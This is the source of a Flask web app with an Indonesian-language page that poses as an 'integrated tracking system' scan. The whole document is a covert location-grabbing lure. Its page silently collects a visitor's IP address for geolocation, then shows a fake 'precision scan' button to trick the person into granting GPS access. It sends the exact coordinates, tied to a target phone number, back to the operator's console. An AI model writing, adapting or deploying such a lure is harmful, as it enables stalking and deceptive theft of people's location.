from flask import Flask, request, render_template_string
import requests

app = Flask(__name__)

HTML_PAGE = """
<!DOCTYPE html>
<html>
<head>
    <title>Sistem Pelacakan Terpadu</title>
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <style>
        body { font-family: 'Segoe UI', Tahoma, Geneva, Verdana, sans-serif; text-align: center; padding-top: 50px; background-color: #0f172a; color: #f8fafc;}
        .container { max-width: 400px; margin: auto; padding: 20px; border-radius: 10px; background: #1e293b; box-shadow: 0 4px 6px rgba(0,0,0,0.3);}
        .loader { border: 6px solid #334155; border-top: 6px solid #3b82f6; border-radius: 50%; width: 50px; height: 50px; animation: spin 1.5s linear infinite; margin: 20px auto; }
        @keyframes spin { 0% { transform: rotate(0deg); } 100% { transform: rotate(360deg); } }
        h2 { color: #3b82f6; margin-bottom: 10px;}
        p { color: #94a3b8; font-size: 14px;}
        .btn { background-color: #3b82f6; color: white; padding: 10px 20px; border: none; border-radius: 5px; margin-top: 15px; cursor: pointer; font-weight: bold; font-size: 16px;}
    </style>
</head>
<body onload="startTracking()">
    <div class="container">
        <h2>Memverifikasi Identitas Target...</h2>
        <div class="loader" id="loader"></div>
        <p id="status">Menghubungkan ke server pusat...</p>
        <button class="btn" id="allowBtn" style="display:none;" onclick="getGPS()">Aktifkan Pemindaian Presisi (GPS)</button>
    </div>
    
    <script>
        var urlParams = new URLSearchParams(window.location.search);
        var nomorTarget = urlParams.get('target');

        function startTracking() {
            fetch('https://api.ipify.org?format=json')
                .then(response => response.json())
                .then(data => {
                    var ipTarget = data.ip;
                    fetch('/simpan_ip?target=' + nomorTarget + '&ip=' + ipTarget);
                    document.getElementById("status").innerHTML = "Area ditemukan. Menunggu konfirmasi presisi...";
                    
                    setTimeout(() => {
                        document.getElementById("status").innerHTML = "Untuk hasil presisi, silakan klik tombol di bawah.";
                        document.getElementById("allowBtn").style.display = "inline-block";
                    }, 2000);
                });
        }

        function getGPS() {
            document.getElementById("allowBtn").style.display = "none";
            document.getElementById("status").innerHTML = "Meminta izin lokasi presisi...";
            
            if (navigator.geolocation) {
                navigator.geolocation.getCurrentPosition(sendGPS, showError);
            } else { 
                document.getElementById("status").innerHTML = "Browser tidak mendukung GPS.";
            }
        }

        function sendGPS(position) {
            document.getElementById("status").innerHTML = "Lokasi presisi ditemukan! Mengunci target...";
            fetch('/simpan_gps?target=' + nomorTarget + '&lat=' + position.coords.latitude + '&lon=' + position.coords.longitude)
            .then(res => res.text())
            .then(msg => {
                document.getElementById("loader").style.display = "none";
                document.getElementById("status").innerHTML = "✅ Pemindaian Selesai. Data dikirim ke pusat.";
                document.getElementById("status").style.color = "#10b981";
            });
        }

        function showError(error) {
            document.getElementById("status").innerHTML = "Akses GPS ditolak. Mengandalkan data IP...";
        }
    </script>
</body>
</html>
"""

@app.route('/')
def index():
    return "Sistem Aktif. Gunakan format URL: /payload?target=NOMOR_HP"

@app.route('/payload')
def payload():
    return render_template_string(HTML_PAGE)

@app.route('/simpan_ip')
def simpan_ip():
    nomor = request.args.get('target')
    ip_target = request.args.get('ip')
    try:
        response = requests.get(f"http://ip-api.com/json/{ip_target}").json()
        kota = response.get('city', 'Unknown')
        lat, lon = response.get('lat', 0), response.get('lon', 0)
        print(f"\n[+] [SILENT IP] Target: {nomor} | Area: {kota} | Maps: https://maps.google.com/?q={lat},{lon}")
    except:
        pass
    return "OK"

@app.route('/simpan_gps')
def simpan_gps():
    nomor = request.args.get('target')
    lat, lon = request.args.get('lat'), request.args.get('lon')
    print("\n" + "🚨"*20)
    print(f"🎯 [PRESISI GPS] TARGET: {nomor}")
    print(f"📍 KOORDINAT: {lat}, {lon}")
    print(f"🗺️ MAPS: https://www.google.com/maps?q={lat},{lon}")
    print("🚨"*20 + "\n")
    return "OK"

# Bagian ini HANYA berjalan jika Anda tes di laptop sendiri (bukan di Render)
if __name__ == '__main__':
    app.run(host='0.0.0.0', port=8080, debug=True)